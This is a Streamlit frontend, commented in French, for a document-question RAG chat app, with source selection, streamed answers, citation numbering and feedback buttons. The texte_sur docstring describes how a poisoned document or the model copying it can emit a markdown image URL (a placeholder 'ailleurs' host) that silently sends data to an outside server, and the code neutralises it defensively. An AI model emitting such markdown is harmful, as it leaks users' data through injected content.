import json
import os
import re
from collections.abc import Iterator
from typing import Any

import httpx
import streamlit as st

API_URL = os.environ.get("API_URL", "http://localhost:8000")
# La clé que l'API exige quand `API_KEY` est posée de son côté. Elle reste sur le
# serveur Streamlit : le navigateur ne la voit jamais.
EN_TETES = {"X-API-Key": os.environ["API_KEY"]} if os.environ.get("API_KEY") else {}
# La même variable que l'API. Vide : une personne seule, aucune connexion demandée.
# Cette page n'est pas une protection : c'est l'API qui vérifie le jeton.
CONNEXION = bool(os.environ.get("OIDC_ISSUER"))

# Doit suivre MAX_HISTORY_MESSAGES de src/api/schemas.py, que ce module ne peut
# pas importer : l'image du frontend ne contient que src/frontend. L'API n'a
# jamais lu que les derniers messages ; envoyer le fil entier grossissait la
# charge utile pour rien, et depuis que la liste est bornee cote schema, une
# conversation assez longue se ferait rejeter en 422.
MAX_HISTORY_MESSAGES = 6

st.set_page_config(
    page_title="RAG Agent Chat",
    layout="wide",
)


# ─── État de session ──────────────────────────────────────────────────────────

def _init_session() -> None:
    defaults: dict[str, Any] = {
        "phase": "search",          # search | select | answer
        "question": "",
        "thread_id": None,
        "groups": [],               # SourceGroup[]
        "selected_ids": set(),      # element_ids cochés
        "answer": None,             # None = pas encore demandée, "" = réponse vide
        "citations": [],
        "passages": [],
        "images": [],
        "chat_history": [],
        "search_count": 0,
        "truncated": False,
        "dropped_contexts": 0,
        # Une seule appréciation par réponse : les boutons disparaissent après.
        "feedback_sent": False,
    }
    for key, val in defaults.items():
        if key not in st.session_state:
            st.session_state[key] = val


_init_session()


# ─── Helpers API ──────────────────────────────────────────────────────────────

def _en_tetes() -> dict[str, str]:
    """La clé d'API, et le jeton de la personne connectée. Relus à chaque appel."""
    if not CONNEXION:
        return EN_TETES
    return {**EN_TETES, "Authorization": f"Bearer {st.user.tokens['access']}"}


def _api_post(path: str, payload: dict[str, Any]) -> dict[str, Any]:
    resp = httpx.post(f"{API_URL}{path}", json=payload, headers=_en_tetes(), timeout=120.0)
    resp.raise_for_status()
    payload_recu: dict[str, Any] = resp.json()
    return payload_recu


class GenerationInterrompueError(Exception):
    """L'API a dit pourquoi elle n'a pas pu répondre."""


def _message_erreur(exc: Exception) -> str:
    """Le motif donné par l'API quand il y en a un, sinon l'erreur technique."""
    if isinstance(exc, httpx.HTTPStatusError):
        if CONNEXION and exc.response.status_code == 401:  # noqa: PLR2004
            return "votre connexion a expiré. Cliquez sur « Se reconnecter », à gauche."
        try:
            detail = exc.response.json()["detail"]
        except (ValueError, KeyError, TypeError):
            return str(exc)
        return f"{detail} (code {exc.response.status_code})"
    return str(exc)


def _retour_a_la_selection() -> None:
    st.session_state.phase = "select"


def _stream_post(path: str, payload: dict[str, Any]) -> Iterator[dict[str, Any]]:
    """POST en SSE : yield chaque événement `data: {...}` décodé."""
    # La génération peut être longue, mais l'API envoie un signal toutes les 15 s :
    # deux minutes de silence veulent dire qu'elle ne répond plus.
    timeout = httpx.Timeout(10.0, read=120.0)
    with httpx.stream(
        "POST", f"{API_URL}{path}", json=payload, headers=_en_tetes(), timeout=timeout
    ) as resp:
        if resp.is_error:
            resp.read()  # le motif est dans le corps, pas encore lu en flux
        resp.raise_for_status()
        for line in resp.iter_lines():
            if line.startswith("data:"):
                yield json.loads(line[len("data:"):].strip())


def _envoyer_appreciation(rating: str, commentaire: str) -> None:
    """Poste l'appréciation, et ne casse rien si elle n'arrive pas.

    Un retour perdu ne doit pas ressembler à une erreur de l'application : la
    capture est de l'observation, et l'utilisateur vient de lire sa réponse.
    """
    try:
        _api_post(
            "/feedback",
            {
                "thread_id": st.session_state.thread_id,
                "rating": rating,
                "comment": commentaire.strip() or None,
            },
        )
        st.session_state.feedback_sent = True
    except httpx.HTTPError as exc:
        st.warning(f"Retour non enregistré : {_message_erreur(exc)}")


def _clear_selection_state() -> None:
    """Purge les états des checkboxes de la question précédente."""
    for key in list(st.session_state.keys()):
        # Les clés de session_state sont typées `str | int` : seules les nôtres
        # nous intéressent, et elles sont des chaînes.
        if isinstance(key, str) and key.startswith(("chunk_", "doc_")):
            del st.session_state[key]


def couleur_pertinence(relevance: float, meilleure: float) -> str:
    """Couleur du badge de pertinence, RELATIVE au meilleur score de la question.

    Les scores d'un cross-encoder ne sont comparables ni d'un modèle à l'autre
    ni d'une question à l'autre : le reranker multilingue rend des valeurs bien
    plus basses que ms-marco, et les seuils absolus hérités affichaient tout en
    rouge — y compris la meilleure source. Ce qui aide à trancher n'est pas la
    valeur absolue mais le rang relatif : « ces sources-là sont les bonnes pour
    cette question ».
    """
    if meilleure <= 0:
        return "red"
    part = relevance / meilleure
    if part >= 0.6:  # noqa: PLR2004
        return "green"
    return "orange" if part >= 0.25 else "red"  # noqa: PLR2004


def situer_passage(chunk: dict[str, Any]) -> str:
    """Libellé qui situe un passage : langue, page, section.

    « p.42 [paragraph] » ne disait rien de ce qu'on s'apprête à cocher. La
    langue compte sur un corpus mixte : une question française ramène
    légitimement des sources anglaises, autant l'annoncer.
    """
    page = chunk.get("page_no") or 0
    ou = f"p.{page}" if page else (chunk.get("label") or "")
    section = chunk.get("section_title") or ""
    if section:
        ou += f" — § {section[:60]}"
    langue = chunk.get("language") or ""
    return f"[{langue}] {ou}" if langue else ou


# Les trois formes par lesquelles le Markdown va chercher ou cache une adresse : une
# image, un lien dont le texte dit autre chose que sa cible, et la définition
# « [x]: adresse » des liens par référence.
_IMAGE = re.compile(r"!(?=\[)")
_LIEN = re.compile(r"\](?=\((?=[^)]*[/\\&:]))")
_DEFINITION = re.compile(r"\](?=:[\s>]*<?\S*[/\\&:])")


def texte_sur(texte: str) -> str:
    """Le même texte, sans image distante ni lien dont l'adresse est cachée.

    Un document piégé, ou le modèle qui le recopie, peut écrire
    « ![x](https://ailleurs/?q=…) » : le navigateur chargerait l'image SANS AUCUN
    CLIC, et préviendrait ce serveur en lui passant ce que l'adresse contient. Une
    espace suffit à défaire la syntaxe ; l'adresse reste lisible et copiable, et un
    exemple de code reste juste. À appeler en DERNIER, sur ce qui part à l'écran.
    """
    texte = _IMAGE.sub("! ", texte)
    return _DEFINITION.sub("] ", _LIEN.sub("] ", texte))


# Tout signe que le Markdown peut interpréter, sauf « | » qui dessine les tableaux.
_PONCTUATION = re.compile(r"[!-/:-@\[-`{}~]")
_FILET = re.compile(r"\|[\s|:-]+")
_MARQUEUR_IMAGE = re.compile(r"\[img:[a-f0-9]{10}\]")
_DEBUT_DE_TABLEAU = re.compile(r"^(\[Tableau\][^|\n]*) (?=\|)", re.M)
_FIN_DE_TABLEAU = re.compile(r"\| (?=\[\d+\]\s*$)", re.M)


def texte_du_passage(texte: str, citations: list[dict[str, Any]]) -> str:
    """Le passage reçu par le modèle, à la lettre : aucune mise en forme n'y agit.

    Chaque signe est échappé, donc ni image, ni lien, ni titre, ni texte barré ou
    renuméroté. Seuls les tableaux restent des tableaux. Nos identifiants deviennent
    les renvois de la réponse, ou disparaissent.
    """
    texte = _MARQUEUR_IMAGE.sub("", numeroter_citations(texte, citations))
    texte = _DEBUT_DE_TABLEAU.sub(r"\1\n\n", texte)
    texte = _FIN_DE_TABLEAU.sub("|\n\n", texte)
    lignes: list[str] = []
    colonnes = 0
    for ligne in texte.split("\n"):
        if _FILET.fullmatch(ligne):
            lignes.append(ligne)
            colonnes = ligne.count("|")
            continue
        utile = ligne.strip()
        colonnes = colonnes if utile else 0  # une ligne vide ferme le tableau
        retrait = "\u00a0" * (len(ligne) - len(ligne.lstrip()))
        propre = _PONCTUATION.sub(r"\\\g<0>", utile)
        if colonnes and ligne.count("|") > colonnes:
            # Les cases en trop d'un tableau disparaîtraient de l'écran, sans un mot.
            propre = propre.replace("|", "\\|")
        # Deux espaces en fin de ligne : le retour à la ligne du document est gardé.
        lignes.append(propre if utile.startswith(("|", "\\|")) else f"{retrait}{propre}  ")
    return "\n".join(lignes)


def numeroter_citations(reponse: str, citations: list[dict[str, Any]]) -> str:
    """Remplace les marqueurs `[src:HASH]` par des renvois numérotés `[1]`.

    Le hash sert au post-processing, pas à la lecture : « le CD est un élément
    central de MLOps [src:203a2f3181] » demande à l'œil de sauter dix caractères
    sans signification. Un renvoi numéroté pointe vers la liste des sources, où
    figurent ouvrage, document, page et section.

    Les identifiants non résolus — inventés par le modèle, ou absents des
    contextes — sont retirés plutôt que laissés bruts : ils ne renvoient à rien.

    Un crochet peut en contenir plusieurs : le modèle écrit volontiers
    « [src:54a896937a, src:822a883a43] ». Chacun reçoit son renvoi. S'il a oublié le
    préfixe, « [54a896937a] » n'est remplacé que si c'est bien une source.
    """
    numeros = {c["element_id"]: index for index, c in enumerate(citations, start=1)}

    def remplacer(correspondance: re.Match[str]) -> str:
        # Le modèle groupe souvent plusieurs sources dans un même crochet :
        # « [src:54a896937a, src:822a883a43] ». On les rend toutes.
        trouves = [
            numeros[eid]
            for eid in re.findall(r"[a-f0-9]{10}", correspondance.group(0))
            if eid in numeros
        ]
        vus = list(dict.fromkeys(trouves))
        if not vus and "src:" not in correspondance.group(0).lower():
            return correspondance.group(0)
        return "".join(f"[{n}]" for n in vus)

    nu = r"[a-f0-9]{10}(?:\s*,\s*[a-f0-9]{10})*\s*"
    return re.sub(rf"\[\s*(?:src:[^\]]*\]|{nu}\](?!\())", remplacer, reponse, flags=re.I)


# Les formules par lesquelles le modèle dit qu'il ne sait pas (`prompts/system.txt`).
# Même liste que `REFUS` dans `scripts/evaluate.py`.
REFUS = ("je n'ai pas trouvé", "i could not find", "i did not find", "aucune information")


def avis_sur_la_reponse(
    reponse: str, citations: list[dict[str, Any]], *, coupee: bool, ecartees: int
) -> list[str]:
    """Ce qui fragilise la réponse, en clair. Vide quand il n'y a rien à dire."""
    if not reponse:
        return ["Le modèle a rendu une réponse vide. Reformulez la question."]
    avis = []
    if coupee:
        avis.append("Réponse coupée avant sa fin : il en manque une partie.")
    if ecartees:
        avis.append(
            f"{ecartees} source(s) choisie(s) n'ont pas été lues, faute de place. "
            "Décochez les moins utiles pour garder les autres."
        )
    refus = any(formule in reponse.lower().replace("’", "'") for formule in REFUS)
    if not citations and not refus:
        avis.append("Cette réponse ne cite aucune source : à vérifier avant de s'en servir.")
    return avis


def _toggle_doc(element_ids: list[str], doc_key: str) -> None:
    """Callback 'Tout sélectionner' : (dé)coche tous les chunks du document."""
    checked = st.session_state[doc_key]
    for eid in element_ids:
        st.session_state[f"chunk_{eid}"] = checked


# ─── UI principale ────────────────────────────────────────────────────────────

st.title("RAG Agent Chat")
if CONNEXION and not st.user.is_logged_in:
    st.write("Connectez-vous pour interroger les documents auxquels vous avez accès.")
    st.button("Se connecter", on_click=st.login)
    st.stop()
st.caption(f"Connecté à {API_URL}")

# ── Barre latérale : historique ───────────────────────────────────────────────
with st.sidebar:
    if CONNEXION:
        st.write(f"Compte : {st.user.get('name') or st.user.get('email') or 'sans nom'}")
        st.button("Se reconnecter", on_click=st.login)
        st.button("Se déconnecter", on_click=st.logout)
    st.header("Historique")
    for msg in st.session_state.chat_history:
        role = "Vous" if msg["role"] == "user" else "Agent"
        st.markdown(texte_sur(f"**{role} :** {msg['content'][:80]}…"))

    if st.session_state.chat_history and st.button("Effacer l'historique"):
        st.session_state.chat_history = []
        st.rerun()


# ═══════════════════════════════════════════════════════════════════════════════
# Phase 1 & 2 : Saisie de la question + affichage des sources
# ═══════════════════════════════════════════════════════════════════════════════

if st.session_state.phase == "search":
    with st.form("question_form"):
        question = st.text_area(
            "Votre question",
            placeholder="Que voulez-vous savoir sur vos documents ?",
            height=80,
        )
        submitted = st.form_submit_button("Rechercher", use_container_width=True)

    if submitted and question.strip():
        st.session_state.question = question.strip()
        with st.spinner("Recherche et classement des sources…"):
            try:
                data = _api_post(
                    "/chat/start",
                    {
                        "question": question.strip(),
                        # Multi-turn : les questions suivantes bénéficient du contexte
                        "chat_history": st.session_state.chat_history[
                            -MAX_HISTORY_MESSAGES:
                        ],
                    },
                )
                st.session_state.thread_id = data["thread_id"]
                st.session_state.groups = data["groups"]
                _clear_selection_state()
                st.session_state.selected_ids = {
                    chunk["element_id"]
                    for group in data["groups"]
                    for chunk in group["chunks"]
                }
                st.session_state.phase = "select"
                st.rerun()
            except httpx.HTTPError as exc:
                st.error(f"Erreur API : {_message_erreur(exc)}")


# ═══════════════════════════════════════════════════════════════════════════════
# Phase 2 : Sélection des sources
# ═══════════════════════════════════════════════════════════════════════════════

elif st.session_state.phase == "select":
    st.subheader(texte_sur(f"Sources trouvées pour : *{st.session_state.question}*"))

    if not st.session_state.groups:
        st.warning("Aucune source trouvée. Essayez une autre question.")
        if st.button("← Nouvelle question"):
            st.session_state.phase = "search"
            st.rerun()
    else:
        selected: set[str] = set()

        # Les scores d'un cross-encoder ne sont pas comparables d'un modèle à
        # l'autre ni d'une question à l'autre : le multilingue rend des valeurs
        # bien plus basses que ms-marco, et des seuils absolus affichaient tout
        # en rouge. Ce qui aide à trancher, c'est le rang RELATIF — « ces
        # sources-là sont les bonnes pour cette question ».
        meilleure = max(
            (g.get("best_relevance") or 0.0 for g in st.session_state.groups), default=0.0
        )

        for rang, group in enumerate(st.session_state.groups):
            filename = group["filename"]
            collection = group.get("collection") or ""
            # Identité réelle du document : deux ouvrages peuvent contenir un
            # chapitre du même nom.
            doc_id = group.get("source_path") or filename
            title = texte_sur(f"{collection} › {filename}" if collection else filename)
            # Pertinence dans [0, 1] : le score brut est un logit de
            # cross-encoder, non borné, illisible tel quel.
            relevance = group.get("best_relevance") or 0.0
            chunks = group["chunks"]
            chunk_ids = [c["element_id"] for c in chunks]

            # Initialiser l'état des checkboxes au premier rendu (tout coché)
            for eid in chunk_ids:
                st.session_state.setdefault(
                    f"chunk_{eid}", eid in st.session_state.selected_ids
                )

            score_badge = (
                f":{couleur_pertinence(relevance, meilleure)}[pertinence : {relevance:.0%}]"
            )

            # Le meilleur document est toujours déplié : replier l'ensemble
            # oblige l'utilisateur à cliquer avant de voir quoi que ce soit.
            with st.expander(f"**{title}** — {score_badge}", expanded=rang == 0):
                # Checkbox document entier : reflète l'état réel des chunks,
                # le callback propage le clic à tous les chunks du document.
                doc_key = f"doc_{doc_id}"
                st.session_state[doc_key] = all(
                    st.session_state[f"chunk_{eid}"] for eid in chunk_ids
                )
                st.checkbox(
                    f"Tout sélectionner ({texte_sur(filename)})",
                    key=doc_key,
                    on_change=_toggle_doc,
                    args=(chunk_ids, doc_key),
                )

                st.divider()
                for chunk in chunks:
                    eid = chunk["element_id"]
                    chunk_relevance = chunk.get("relevance") or 0.0
                    text_preview = texte_sur(chunk["document"][:200])

                    checked = st.checkbox(
                        texte_sur(f"{situer_passage(chunk)} · {chunk_relevance:.0%}"),
                        key=f"chunk_{eid}",
                        help=text_preview,
                    )
                    if checked:
                        selected.add(eid)

        st.session_state.selected_ids = selected
        st.info(f"**{len(selected)}** passage(s) sélectionné(s)")

        col1, col2 = st.columns([3, 1])
        with col1:
            if st.button(
                "Générer la réponse",
                use_container_width=True,
                disabled=len(selected) == 0,
            ):
                if not selected:
                    st.error("Sélectionnez au moins une source.")
                else:
                    st.session_state.phase = "answer"
                    st.rerun()
        with col2:
            if st.button("← Retour", use_container_width=True):
                st.session_state.phase = "search"
                st.rerun()


# ═══════════════════════════════════════════════════════════════════════════════
# Phase 3-5 : Génération de la réponse
# ═══════════════════════════════════════════════════════════════════════════════

elif st.session_state.phase == "answer":
    st.subheader(texte_sur(st.session_state.question))

    answer_placeholder = st.empty()

    if st.session_state.answer is None:
        try:
            answer_placeholder.markdown("⏳ _Reconstruction du contexte…_")
            acc = ""
            for event in _stream_post(
                "/chat/resume",
                {
                    "thread_id": st.session_state.thread_id,
                    "question": st.session_state.question,
                    "selected_element_ids": list(st.session_state.selected_ids),
                    "stream": True,
                },
            ):
                if event.get("reset"):
                    # Nouvelle génération (boucle agentique) : on repart de zéro
                    acc = ""
                    answer_placeholder.markdown("_Recherche supplémentaire…_")
                elif "token" in event:
                    acc += event["token"]
                    answer_placeholder.markdown(texte_sur(acc) + " ▌")
                elif "error" in event:
                    raise GenerationInterrompueError(event["error"])
                elif event.get("done"):
                    st.session_state.answer = event.get("answer", acc)
                    st.session_state.citations = event.get("citations", [])
                    st.session_state.images = event.get("images", [])
                    st.session_state.passages = event.get("passages", [])
                    st.session_state.search_count = event.get("search_count", 1)
                    st.session_state.truncated = event.get("truncated", False)
                    st.session_state.dropped_contexts = event.get("dropped_contexts", 0)

            if st.session_state.answer is None:
                raise GenerationInterrompueError("La réponse s'est interrompue avant la fin.")

            # Ajouter à l'historique
            if st.session_state.answer:
                st.session_state.chat_history.append(
                    {"role": "user", "content": st.session_state.question}
                )
                st.session_state.chat_history.append(
                    {"role": "assistant", "content": st.session_state.answer}
                )

        except (httpx.HTTPError, GenerationInterrompueError) as exc:
            answer_placeholder.empty()
            st.error(f"Erreur lors de la génération : {_message_erreur(exc)}")
            # `on_click` et non un test du bouton : le clic rejoue la page, qui
            # relancerait la génération avant d'arriver jusqu'ici.
            st.button("← Retour à la sélection", on_click=_retour_a_la_selection)
            st.stop()

    answer: str = st.session_state.answer
    answer_placeholder.markdown(
        texte_sur(numeroter_citations(answer, st.session_state.citations))
    )
    for avis in avis_sur_la_reponse(
        answer,
        st.session_state.citations,
        coupee=st.session_state.truncated,
        ecartees=st.session_state.dropped_contexts,
    ):
        st.warning(avis)

    # ── Passages entiers ──────────────────────────────────────────────────────
    # Avant les images et les extraits : une consigne oubliée ne se voit qu'ici.
    if st.session_state.passages:
        st.markdown("**La réponse peut oublier une consigne : vérifiez dans le texte.**")
        # Sur un téléphone, un tableau large sortait de l'écran sans pouvoir défiler.
        st.html(
            "<style>[data-testid=stExpander] table {display: block; overflow-x: auto}"
            "@media (max-width: 640px) {[data-testid=stExpander] :is(th, td)"
            "{padding: .25rem .35rem !important; font-size: .85rem}}</style>"
        )
        numeros = {c["element_id"]: n for n, c in enumerate(st.session_state.citations, start=1)}
        for passage in st.session_state.passages:
            nom = " › ".join(filter(None, (passage["collection"], passage["filename"])))
            if passage["section_title"]:
                nom += f" — § {passage['section_title'][:120]}"
            renvois = "".join(f"[{numeros[i]}]" for i in passage["element_ids"] if i in numeros)
            with st.expander(texte_sur(f"Lire le passage entier : {nom} {renvois}")):
                st.markdown(texte_du_passage(passage["texte"], st.session_state.citations))

    # ── Images ────────────────────────────────────────────────────────────────
    if st.session_state.images:
        st.subheader("Images référencées")
        cols = st.columns(min(len(st.session_state.images), 3))
        for i, img in enumerate(st.session_state.images):
            with cols[i % 3]:
                url = img["media_url"]
                caption = f"[img:{img['element_id']}]"
                try:
                    # Chemin proxy /media : on télécharge via l'API (le navigateur ne
                    # voit pas le réseau Docker interne). Toute autre adresse est
                    # refusée : le navigateur irait la chercher lui-même.
                    if url.startswith("/media/"):
                        resp = httpx.get(f"{API_URL}{url}", headers=_en_tetes(), timeout=30.0)
                        resp.raise_for_status()
                        st.image(resp.content, caption=caption)
                    else:
                        st.caption(f"Image indisponible : {caption}")
                except httpx.HTTPError:
                    st.caption(f"Image indisponible : {caption}")

    # ── Citations ─────────────────────────────────────────────────────────────
    if st.session_state.citations:
        # Dépliée : c'est le livrable, pas une annexe.
        with st.expander(
            f"Sources utilisées ({len(st.session_state.citations)})", expanded=True
        ):
            for numero, citation in enumerate(st.session_state.citations, start=1):
                book = citation.get("collection") or ""
                name = f"{book} › {citation['filename']}" if book else citation["filename"]
                where = [f"p.{citation['page_no']}"] if citation.get("page_no") else []
                if citation.get("section_title"):
                    where.append(f"§ {citation['section_title']}")
                suffix = ", ".join(where)
                st.markdown(texte_sur(
                    f"**[{numero}]** **{name or 'document inconnu'}**"
                    + (f" — {suffix}" if suffix else "")
                    + f"  `[src:{citation['element_id']}]`  \n"
                    f"  _{citation['text_excerpt']}_"
                ))

    if st.session_state.search_count > 1:
        st.caption(f"{st.session_state.search_count} recherche(s) effectuée(s)")

    # ── Appréciation ──────────────────────────────────────────────────────────
    # Deux boutons, pas une échelle : personne ne remplit une échelle. C'est la
    # seule annotation humaine que le système puisse récolter sur une RÉPONSE —
    # les décochages, eux, ne parlent que des sources.
    st.divider()
    if st.session_state.feedback_sent:
        st.caption("Merci, votre retour est enregistré.")
    else:
        st.markdown("**Cette réponse vous a-t-elle servi ?**")
        commentaire = st.text_input(
            "Commentaire (facultatif)",
            key="feedback_comment",
            placeholder="Ce qui manquait, ce qui était faux…",
        )
        col_utile, col_inutile, _ = st.columns([1, 1, 3])
        with col_utile:
            if st.button("Utile", use_container_width=True):
                _envoyer_appreciation("utile", commentaire)
                st.rerun()
        with col_inutile:
            if st.button("Inutile", use_container_width=True):
                _envoyer_appreciation("inutile", commentaire)
                st.rerun()

    st.divider()
    col1, col2 = st.columns([2, 1])
    with col1:
        if st.button("Nouvelle question", use_container_width=True):
            # Réinitialiser pour une nouvelle question
            st.session_state.phase = "search"
            st.session_state.answer = None
            st.session_state.citations = []
            st.session_state.passages = []
            st.session_state.images = []
            st.session_state.groups = []
            st.session_state.selected_ids = set()
            # Sans cette remise à zéro, la question suivante afficherait le
            # remerciement de la précédente et ne serait jamais appréciable.
            st.session_state.feedback_sent = False
            st.rerun()
    with col2:
        if st.button("← Modifier les sources", use_container_width=True):
            # La réponse va être refaite : l'échange qu'elle remplace quitte
            # l'historique, sinon la question y figurerait deux fois.
            if st.session_state.answer:
                del st.session_state.chat_history[-2:]
            st.session_state.phase = "select"
            st.session_state.answer = None
            st.session_state.feedback_sent = False
            st.rerun()
